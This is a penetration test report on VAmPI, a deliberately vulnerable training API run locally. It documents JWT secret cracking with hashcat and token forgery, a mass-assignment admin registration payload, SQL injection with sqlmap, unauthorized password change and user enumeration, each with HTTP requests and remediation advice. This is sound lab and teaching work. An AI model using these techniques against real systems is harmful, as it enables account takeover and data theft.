# Penetration Testing Report

## VAmPI

**Date:** 2026-11-23

**Author:** Essentials

**Assessment Type:** API Penetration Test

**Target:** VAmPI

**Operating System:** Linux

**Assessment Status:** Completed

**Report Classification:** Technical Security Assessment - Lab Environment

# 1. Executive Summary

This report presents the results of an API penetration test conducted against VAmPI, a deliberately vulnerable training application. The assessment was performed in an authorized lab environment and focused on identifying security weaknesses that could lead to unauthorized access and privilege escalation. Endpoints tested without findings are listed in Section 5.

## 1.1 Risk Rating

Severity was assigned based on exploitability, impact, and data sensitivity.

## 1.2 Overall Result

The target was fully compromised. Both user-level and admin-level access were successfully obtained through multiple vulnerabilities.

## 1.3 Key Findings

During the assessment, several critical and medium-risk issues were identified:

* JWT bypass via weak signing key, allowing an attacker to access the admin account | **Critical**

* Mass assignment (admin: true) allowing creation of an account with admin privileges | **Critical**

* **/users/v1/{username}** endpoint returns user data in plaintext without authentication and rate limiting | **Critical**

* **/users/v1** retrieves all users' email addresses and usernames | **Critical**

* Full DB dump using SQL injection through the /users/v1/{username} endpoint | **Critical**

* Unauthorized password change through /users/v1/{username}/password endpoint which can lead to account takeover | **Critical**

* The /users/v1/_debug endpoint returning every user's data in plaintext without authentication (admin, email, password, username) | **Critical**

* User enumeration | **Medium**

* Missing rate limiting | **Medium**

## 1.4 Business Impact

An attacker with network access could achieve an account with admin privileges through JWT bypass or by adding admin: true while registering an account, read every user's data without authentication, dump the entire database through a SQL injection vulnerability, or change other users' passwords.

## 1.5 Priority Recommendations

1. **JWT bypass via weak signing key** - Replace the weak JWT secret with a strong, randomly generated key stored in a secret manager, and rotate it immediately to invalidate all forged tokens.

2. **Mass assignment (admin: true)** - Implement an allowlist of accepted fields on registration and profile update endpoints, so privilege fields such as **admin: true** are rejected and only assignable via a dedicated admin endpoint.

3. **Unauthenticated access to user data** - Enforce authentication and object-level authorization on every endpoint that returns user data, and verify that the requested resource belongs to the authenticated user.

4. **Full DB dump via SQL injection** - Replace string-concatenated queries with parameterized statements and validate input on the **username** parameter.

5. **Unauthorized password change** - Require the current password and a valid authorization check before any credential change, and bind the action to the authenticated user's own account.

6. **/users/v1/_debug endpoint exposing plaintext user data** - Remove the debug endpoint from all environments and never return sensitive fields such as passwords in API responses.

7. **User enumeration** - Return a single generic error message for all authentication failures (e.g., "Invalid credentials") regardless of whether the username exists.

8. **Missing rate limiting** - Implement per-IP and per-account rate limiting with exponential backoff and account lockout on the login endpoint.

## 1.6 Overall Security Posture

The security level of the target is considered high risk. Immediate remediation of the identified issues is strongly recommended.

# 2. Scope and Objectives

## 2.1 Scope

The assessment was limited to VAmPI, a vulnerable training application.

| Attribute | Details |
|---|---|
|Target | VAmPI|
|Address | 127.0.0.1:5000|
|Assessment environment | Authorized vulnerable training application|

**Exposed endpoints:**

* /books/v1

* /books/v1/{book_title}

* /me

* /users/v1

* /users/v1/_debug

* /users/v1/login

* /users/v1/register

* /users/v1/{username}

* /users/v1/{username}/email

* /users/v1/{username}/password

* /createdb (setup endpoint)

## 2.2 Objectives

The primary objectives were to:

* Enumerate exposed endpoints and assess their authentication and authorization controls

* Identify and exploit vulnerabilities

* Investigate vulnerable endpoints and recover potentially exposed credentials or logic flaws

* Demonstrate the impact of the identified weaknesses using evidence of compromise.

# 3. Methodology

The assessment followed a structured API penetration testing workflow consisting of the following phases:

1. **Reconnaissance:** Identification of exposed endpoints

2. **Enumeration:** Discovery of exposed endpoints, HTTP methods, authentication, and authorization controls

3. **Exploitation:** Identification of possible vulnerabilities and exploiting them

4. **Credential discovery:** Extraction of user credentials via exposed endpoints and SQL injection

5. **Privilege escalation:** Using a vulnerability to achieve an account with admin privileges

6. **Verification:** Confirmation of elevated privileges

**Tools used:**

* Burp Suite

* sqlmap

# 4. Reconnaissance and Endpoint Enumeration

## 4.1 Creating database

Before discovering and enumerating exposed endpoints, I visited http://127.0.0.1:5000/createdb so the application could create data for testing.

## 4.2 Endpoint Enumeration

To enumerate exposed endpoints, I visited the Swagger UI at http://127.0.0.1:5000/ui/. After visiting it, I successfully enumerated the exposed endpoints, HTTP methods, authentication, and authorization controls.

**Results:**

| Endpoint | HTTP Method | Authentication Required | Requires Admin Privileges | Function |
|---|---|---|---|---|
/books/v1 | GET | No | No | Retrieves all books
/books/v1 | POST | Yes | No | Adds a new book
/books/v1/{book_title} | GET | Yes | No | Retrieves book by title along with secret
/createdb | GET | No | No | Creates and populates the database with dummy data
/me | GET | Yes | No | Retrieves the currently logged-in user
/users/v1 | GET | No | No | Retrieves all users
/users/v1/_debug | GET | No | No | Retrieves all details for all users
/users/v1/login | POST | No | No | Logs in to VAmPI
/users/v1/register | POST | No | No | Registers a new user
/users/v1/{username} | DELETE | Yes | Yes | Deletes user by username (Only Admins)
/users/v1/{username} | GET | No | No | Retrieves user by username
/users/v1/{username}/email | PUT | Yes | No | Updates user's email
/users/v1/{username}/password | PUT | Yes | No | Updates user's password

**Note:** "Yes" in "Authentication Required" means a valid JWT is required. It does not mean object-level authorization is enforced. For example, *PUT /users/v1/{username}/password* requires authentication but does not verify that the authenticated user owns the target account - see finding "Unauthorized password change".

# 5. Tested but Not Vulnerable

List of endpoints that were not vulnerable:

* **/me** - Tested for IDOR/BOLA, returns only the authenticated user's data. No finding.

* **/createdb** - Setup endpoint, not part of the attack surface. Listed for completeness.

* **/users/v1/{username}/email** - Tested for unauthorized email change, the endpoint correctly enforces object-level authorization. No finding.

* **/books/v1/{book_title}** - Tested for BOLA on the *secret* field, the endpoint correctly returns only the authenticated user's secret. No finding.

# 6. Detailed Findings

## F-01: JWT bypass via weak signing key

**Severity:** Critical

**Endpoint/Component:** POST /users/v1/login

**OWASP Reference:** API2:2023 - Broken Authentication

**Description**

The application signs JWTs with a weak, guessable secret. An attacker who obtains a valid token can crack the signing key and forge a new token with arbitrary claims. By changing the **sub** claim to **"admin"**, the attacker gains administrative access. By setting **exp** to a far-future timestamp, the attacker can extend the token's lifetime beyond its intended expiration.

**Steps to Reproduce**

1. Log in via POST /users/v1/login with valid credentials and capture the JWT from the response.

2. Crack the HMAC secret offline using hashcat with a wordlist:
   
   hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt

3. Decode the payload and modify two claims:

   - "sub": "admin" 
   
   - "exp": <future Unix timestamp, e.g. 1895445914>

4. Re-sign the modified token with the recovered secret using jwt.io: 

   Open https://jwt.io/ and paste the modified token into the Encoded field.

   In the Decoded section, verify that the payload contains the modified claims ("sub": "admin" and the future "exp").

   Scroll down to the Verify Signature section.

   Paste the recovered secret into the input field (e.g., your-256-bit-secret).

   Ensure the Algorithm is set to HS256.

   Copy the newly generated token from the Encoded field - this is the forged token.

5. Send an administrative request with the forged token:
 
   GET /me HTTP/1.1

   Authorization: Bearer [REDACTED]

6. Verify success: the API returns 200 OK and the "admin" field equals true, confirming admin-level access.

**Evidence**

#### 1. Logging and capturing the JWT token

Request:

POST /users/v1/login HTTP/1.1

Content-Type: application/json

{
      "password":"[REDACTED]",
      "username":"test"
}

Response:

HTTP/1.1 200 OK

{
      "auth_token":"[REDACTED]",
      "message":"Successfully logged in.",
      "status":"success"
}

#### 2. Payload after manipulation

{
      "exp": 1895450935,
      "iat": 1795450875,
      "sub": "admin"
}

#### 3. Proof that the forged token grants admin access

Request:

GET /me HTTP/1.1

Authorization: Bearer [REDACTED]

Response:

HTTP/1.1 200 OK

{
      "data":{
            "admin":true,
            "email":"admin@mail.com",
            "username":"admin"
      },
      "status":"success"
}

**Impact**

A weak JWT secret allows an attacker to brute-force the signing key and forge tokens with arbitrary privileges. In practice, it means full application takeover. An attacker can impersonate any user, including an administrator, and gain access to all administrative functions. From a business perspective, it leads to the loss of data confidentiality and integrity - an attacker can read, modify, and delete other users' data. It can also result in compliance violations if user data is subject to protection (e.g., GDPR). 

**Remediation**

1. Replace the weak secret with a strong, random key of at least 256 bits, generated by a cryptographically secure generator, not a manually chosen password.

2. Store the key in a secret manager (e.g., HashiCorp Vault, AWS Secrets Manager) instead of in source code, configuration files, environment variables, or repositories.

3. Implement key rotation and revoke all active tokens after each rotation, so forged tokens expire immediately.

4. Shorten token lifetime (TTL) to a few minutes and implement refresh token rotation to limit the window of exploitation for an intercepted token.

## F-02: Mass assignment (admin: true)

**Severity:** Critical

**Endpoint/Component:** POST /users/v1/register

**OWASP Reference:** API3:2023 - Broken Object Property Level Authorization

**Description**

The application allows an attacker to edit the JSON payload during registration without a server-side check verifying whether the user has permission to modify or add payload fields. By adding **admin: true** during registration, an attacker can create an account with admin privileges. This occurs because the server binds all fields from the request body directly to the user object, without an allowlist of accepted fields.

**Steps to Reproduce**

1. Register a new account via POST /users/v1/register by adding **admin: true** to the JSON request body.

2. Log in via POST /users/v1/login with the credentials used during registration and capture the JWT from the response.

3. Send a GET /me request with the **Authorization: Bearer [TOKEN]** header to verify whether the newly registered account has the **admin: true** field.

**Evidence**

**1. Register a new account**

Request:

POST /users/v1/register HTTP/1.1

Content-Type: application/json

{
      "email":"test1@test1.com",
      "password":"[REDACTED]",
      "username":"test1",
      "admin":true
}

Response:

HTTP/1.1 200 OK

{
      "message":"Successfully registered. Login to receive an auth token.",
      "status":"success"
}

**2. Logging and capturing the JWT token**

Request:

POST /users/v1/login HTTP/1.1

Content-Type: application/json

{
      "password":"[REDACTED]",
      "username":"test1"
}

Response:

HTTP/1.1 200 OK

{
      "auth_token":"[REDACTED]",
      "message":"Successfully logged in.",
      "status":"success"
}

**3. Verify admin: true field**

Request:

GET /me HTTP/1.1

Authorization: Bearer [REDACTED]

Response:

HTTP/1.1 200 OK

{
      "data":{
            "admin":true,
            "email":"test1@test1.com",
            "username":"test1"
      },
      "status":"success"
}

**Impact**

Mass assignment allows an attacker to create an account with admin privileges without any prior authorization. In practice, it means full application takeover - the attacker gains access to all administrative functions and can also read and modify other users' data and delete accounts. From a business point of view, it leads to a complete loss of confidentiality, integrity, and availability.

**Remediation**

1. Implement an allowlist of accepted fields on registration and profile edit endpoints, so fields such as **admin** are rejected.

2. Map the request body explicitly to internal properties instead of binding the raw request body to the model.

3. Grant admin privileges only through a dedicated, authorized endpoint - never during registration or profile editing.

## F-03: Endpoint returns user data in plaintext without authentication

**Severity:** Critical

**Endpoint/Component:** GET /users/v1/{username}

**OWASP Reference:** API1:2023 - Broken Object Level Authorization

**Description**

The application allows an attacker to read any user's username and email address through the /users/v1/{username} endpoint. The endpoint has no rate limiting, so an attacker can collect every user's username and email address within a couple of minutes. Chaining this vulnerability with the unauthorized password change vulnerability (F-06) allows an attacker to compromise user accounts and the entire application.

**Steps to Reproduce**

1. Send a GET /users/v1/{username} request, replacing {username} with any existing username, and verify that the response body contains the chosen user's username and email address.

**Evidence**

**1. Sending GET request and verifying the response**

Request:

GET /users/v1/admin HTTP/1.1

Response:

HTTP/1.1 200 OK

{      
      "username":"admin",
      "email":"admin@mail.com"
}

**Impact**

The endpoint returns the chosen account's username and email address without authentication. An attacker can collect every user's data in a couple of minutes because the endpoint has no rate limiting. As a result, the attacker gains a full list of users' usernames and email addresses, which can be used for phishing, credential stuffing, and social engineering attacks. Chaining this vulnerability with the unauthorized password change vulnerability (F-06) can lead to full takeover of user accounts, including the admin account, and potentially the entire application. From a business perspective, it leads to a complete loss of data confidentiality and integrity. It can also result in compliance violations if user data is subject to protection (e.g., GDPR). 

**Remediation**

1. Require authentication on all endpoints that contain user data; no single endpoint should return any data without a valid token.

2. Implement object-level authorization, verify that an authorized user has access to the requested resource, not only that the token is valid.

3. Limit returned data to the minimum necessary, do not return fields containing email addresses, usernames, or passwords unless they are required in the specific context (principle of least exposure).

4. Implement rate limiting on endpoints that contain user data to limit mass data harvesting.

## F-04: Endpoint returns email addresses and usernames without authentication 

**Severity:** Critical

**Endpoint/Component:** GET /users/v1

**OWASP Reference:** API1:2023 - Broken Object Level Authorization

**Description**

The application allows the attacker to read users' email addresses and usernames through the /users/v1 endpoint. The endpoint does not require authentication, so an attacker can retrieve a list of every user's sensitive data within a couple of minutes. The lack of rate limiting at the endpoint enables mass data harvesting.

**Steps to Reproduce**

1. Send a GET /users/v1 request without an authentication token.

2. Verify that the response contains users' email addresses and usernames.

**Evidence**

**1. Sending a GET request without authentication**

Request:

GET /users/v1 HTTP/1.1

Response:

{
   "users": [
      {
         "email": "mail@mail.com",
         "username": "name1"
      },
      {
         "email": "mail2@mail.com",
         "username": "name2"
      },
      {
         "email": "admin@mail.com",
         "username": "admin"
      }
   ]
}

**Impact**

The endpoint returns all users' email addresses and usernames without authentication. The attacker can retrieve a list containing every user's sensitive data within a couple of minutes, because the endpoint does not have rate limiting. Harvested data can be used in phishing campaigns, credential stuffing, and social engineering attacks. From a business perspective, it can result in compliance violations if user data is subject to protection (e.g., GDPR). 

**Remediation**

1. Require authentication on all endpoints that contain user data; no single endpoint should return any data without a valid token.

2. Implement object-level authorization, verify that the authenticated user has access to the requested resource, and not only that the token is valid.

3. Limit returned data to the absolute minimum, do not return fields containing email addresses, passwords, and usernames unless they are required (principle of minimum exposure).

4. Implement rate limiting on endpoints that contain any user data to limit mass data harvesting.

## F-05: Full database dump through SQL injection

**Severity:** Critical

**Endpoint/Component:** GET /users/v1/{username}

**OWASP Reference:** API8:2023 - Security Misconfiguration

**Description**

The application is vulnerable to SQL injection in the **username** parameter of the /users/v1/{username} endpoint. An attacker can inject a malicious SQL query, which allows reading all tables and data from the database. This leads to a full database dump, including usernames, email addresses, and other sensitive data. The lack of parameterized queries and input validation enables this attack. 

**Steps to Reproduce**

1. Send a GET /users/v1/{username}' request to confirm a SQL injection.

2. Use sqlmap to automate the tables dump: sqlmap -u "http://127.0.0.1:5000/users/v1/testtest" --tables --batch

3. Verify that the results contain all database data, including the books and users tables.

**Evidence**

**1. Sending a test request containing SQL injection**

Request:

GET /users/v1/testtest' HTTP/1.1

Response:

HTTP/1.1 500 Internal Server Error

**2. Retrieving data using sqlmap**

Command: sqlmap -u "http://127.0.0.1:5000/users/v1/testtest" --tables --batch

**3. Database tables dump**

[2 tables]

|  books  |

|  users  |

**Impact**

SQL injection allows the attacker to read all database data, including usernames, book secrets, and other sensitive data. It leads to a complete loss of data confidentiality and integrity. It can also enable privilege escalation and account takeover, including the administrative account. From a business perspective, it can result in compliance violations if user data is subject to protection (e.g., GDPR). 

**Remediation**

1. Replace string-concatenated queries with parameterized statements (prepared statements) to prevent SQL injection.
 
2. Validate and sanitize input data on the username parameter - accept only allowed characters.

3. Implement the principle of least privilege for the database account used by the application.

4. Implement a WAF or add SQL injection detection rules at the application level.

## F-06: Unauthorized password change

**Severity:** Critical

**Endpoint/Component:** PUT /users/v1/{username}/password

**OWASP Reference:** API1:2023 - Broken Object Level Authorization

**Description**

The application allows the attacker to change any user's password, using the /users/v1/{username}/password endpoint. The endpoint requires authentication, but does not verify if the authenticated user is the owner of the targeted account. An attacker can change the password of any user, including the administrator's, which can lead to full account takeover. The absence of ownership verification and of a requirement to provide the current password enables this attack.

**Steps to Reproduce**

1. Log in as any user and fetch a JWT.

2. Send a PUT /users/v1/{username}/password request with an authentication token, replacing {username} with the targeted account (e.g. admin).

3. Verify that the response contains a 204 NO CONTENT HTTP code, and that the password was successfully changed.

4. Log in to the targeted account using the new password.

**Evidence**

**1. Sending the PUT request changing password**

Request: 

PUT /users/v1/admin/password HTTP/1.1
Authorization: Bearer [REDACTED]
Content-Type: application/json

{
      "password":"[REDACTED]"
}

Response:

HTTP/1.1 204 NO CONTENT

**2. Logging in with the new password**

Request:

POST /users/v1/login HTTP/1.1
Content-Type: application/json

{
      "password":"[REDACTED]",
      "username":"admin"
}

Response:

HTTP/1.1 200 OK

{
      "auth_token":"[REDACTED]",
      "message":"Successfully logged in.",
      "status":"success"
}

**Impact**

Unauthorized password change allows the attacker to take over any chosen user's account, including the administrator's. An attacker does not have to know the actual password - the only requirement is an authentication token. It leads to full user account takeover. From a business perspective, it can result in compliance violations if user data is subject to protection (e.g., GDPR). 

**Remediation**

1. Require the current password before a password change.

2. Verify that the authenticated user is the owner of the target account (object-level authorization).

3. Limit the password change endpoint to the account owner only - an administrator should not be allowed to change other users' passwords without a dedicated, authorized process.

4. Implement rate limiting on the password change endpoint to prevent brute-force attacks.

## F-07: Endpoint /users/v1/_debug reveals sensitive data

**Severity:** Critical

**Endpoint/Component:** GET /users/v1/_debug

**OWASP Reference:** API8:2023 - Security Misconfiguration / API3:2023 - Broken Object Property Level Authorization

**Description**

The application has exposed the /users/v1/_debug debug endpoint, which retrieves users' email addresses, usernames, passwords, and admin flags. The endpoint should not be available in the production environment. Exposing the endpoint allows the attacker to harvest a list of users' sensitive data within a couple of minutes. 

**Steps to Reproduce**

1. Send a GET /users/v1/_debug request without authentication.

2. Verify that the server response contains a 200 OK HTTP code and sensitive data.

**Evidence**

**1. Sending a GET /users/v1/_debug request and verifying the response**

Request:

GET /users/v1/_debug HTTP/1.1

Response:

{
   "users": [
      {
         "admin": false,
         "email": "mail1@mail.com",
         "password": "[REDACTED]",
         "username": "name1"
      },
      {
         "admin": false,
         "email": "mail2@mail.com",
         "password": "[REDACTED]",
         "username": "name2"
      },
      {
         "admin": true,
         "email": "admin@mail.com",
         "password": "[REDACTED]",
         "username": "admin"
      }
   ]
}

**Impact**

Exposing users' sensitive data through the /users/v1/_debug endpoint allows the attacker to harvest a list of users' data containing usernames, email addresses, passwords, and admin flags. Harvested data can be used in phishing campaigns, credential stuffing, and social engineering attacks. From a business perspective, it can result in compliance violations if user data is subject to protection (e.g., GDPR). 

**Remediation**

1. Do not expose the /users/v1/_debug endpoint.

2. If the debug endpoint is necessary in development, limit access only to authorized administrative accounts and only from trusted IP addresses.

3. Make sure that no sensitive data (e.g. passwords, email addresses, and usernames) is returned through any debug/diagnostic endpoints.

4. Perform a review of every available similar debug/diagnostic endpoint.

## F-08: User enumeration

**Severity:** Medium

**Endpoint/Component:** POST /users/v1/register | POST /users/v1/login

**OWASP Reference:** API2:2023 - Broken Authentication

**Description**

The application reveals whether a given user exists in the system through different responses from the login and registration endpoints. Registering or logging in with an existing username and an invalid password returns different messages ("User already exists. Please Log in." on registration, "Password is not correct for the given username." on login). The attacker can enumerate existing users without authentication or authorization. 

**Steps to Reproduce**

1. Send a POST /users/v1/register request with an existing username (e.g. admin) and arbitrary values in the password and email fields.

2. Verify that the server returns the "User already exists. Please Log in." message.

3. Send a POST /users/v1/login request with an existing username and an invalid password.

4. Verify that the server returns the "Password is not correct for the given username." message.

**Evidence**

**1. Registering an account with an existing username**

Request:

POST /users/v1/register HTTP/1.1

Content-Type: application/json

{
   "email":"admin@mail.com",
   "password":"[REDACTED]",
   "username":"admin"
}

Response:

HTTP/1.1 200 OK

{
   "status":"fail",
   "message":"User already exists. Please Log in."
}


**2. Logging in with a valid username and an invalid password**

Request:

POST /users/v1/login HTTP/1.1

Content-Type: application/json

{
   "password":"InvalidPassword123",
   "username":"admin"
}

Response:

HTTP/1.1 200 OK

{
   "status":"fail",
   "message":"Password is not correct for the given username."
}

**3. Logging in with a non-existing username**

Request:

POST /users/v1/login HTTP/1.1
Content-Type: application/json

{
   "password":"InvalidPassword",
   "username":"NonExistingUsername"
}

Response:

HTTP/1.1 200 OK

{
   "status":"fail",
   "message":"Username does not exist"
}

**Impact**

User enumeration allows the attacker to determine which accounts exist in the system without authentication or authorization and without rate limiting. A harvested list of usernames helps prepare phishing attacks, credential stuffing, and brute-force attacks, and chaining the user enumeration vulnerability with the unauthorized password change vulnerability (F-06) helps significantly with account takeover. From a business perspective, it can result in compliance violations if user data is subject to protection (e.g., GDPR). 

**Remediation**

1. Return the same, single response to all failed login and registration requests (e.g. "Invalid credentials" or "Unable to process the request"), regardless of whether the username exists.

2. Use the same HTTP status code and a similar response time in both cases, so that the difference is not revealed through the status code, response body, or timing.

3. Implement rate limiting on endpoints that contain login and registration functions (per IP address and per account), to limit mass enumeration.

4. Consider implementing email address verification after registration instead of disclosing in the response that an account already exists.

5. Monitor and alert on unusual activity (e.g. mass login and registration requests from one source).

## F-09: Unrestricted number of requests (rate limiting)

**Severity:** Medium

**Endpoint/Component:** POST /users/v1/login, POST /users/v1/register, PUT /users/v1/{username}/password, GET /users/v1, GET /users/v1/{username}, GET /users/v1/_debug

**OWASP Reference:** API4:2023 - Unrestricted Resource Consumption

**Description**

The application does not restrict the number of requests sent to the authentication and user-data endpoints. As reported in F-03, F-04, F-07, and F-08, the endpoints can be requested many times without rate limiting, which can lead to harvesting users' data within a couple of minutes and enumerating existing usernames without authorization. The same lack of rate limiting exists in the password change endpoint (F-06), which allows multiple password-guessing attempts.

**Steps to Reproduce**

1. Send a series of POST requests to the /users/v1/login endpoint with different usernames and invalid passwords at short intervals.

2. Verify that the server still processes requests and returns the messages described in F-08, without rate-limit responses or increasing response delays.

3. Send a series of GET /users/v1 and GET /users/v1/_debug requests without authorization.

4. Verify that every request responds with the user data described in F-03, F-04, and F-07 and that throttling is not applied.

5. Send a series of PUT /users/v1/{username}/password requests with an authorization token and different passwords; verify that the responses are not limited.

**Evidence**

Requests and responses were not captured for this finding. The absence of rate limiting is documented in F-03, F-04, F-07, and F-08, where mass data harvesting, collecting user data, and repeating authentication requests were described. No additional evidence was provided.

**Impact**

The lack of rate limiting allows an attacker to automate credential stuffing and brute-force attacks against the login endpoint, enumerate existing usernames (F-08), and harvest user data at scale (F-03, F-04, F-07). It increases the impact of the unauthorized password change (F-06) and the account-takeover risk. From a business perspective, it can result in compliance violations if user data is subject to protection (e.g., GDPR).

**Remediation**

1. Implement request rate limits per IP address and per account, with progressive delays and temporary account lockout after multiple failed login attempts, as recommended in Section 1.5, Recommendation 8.

2. Apply the same restrictions to the registration and password-change endpoints to limit mass account creation abuse and username enumeration.

3. Apply restrictions to endpoints that return user data: GET /users/v1, GET /users/v1/{username}, and GET /users/v1/_debug.

4. Respond with a consistent 429 Too Many Requests response after the request limit is exceeded, and monitor and alert on an unusual number of requests from the same source.
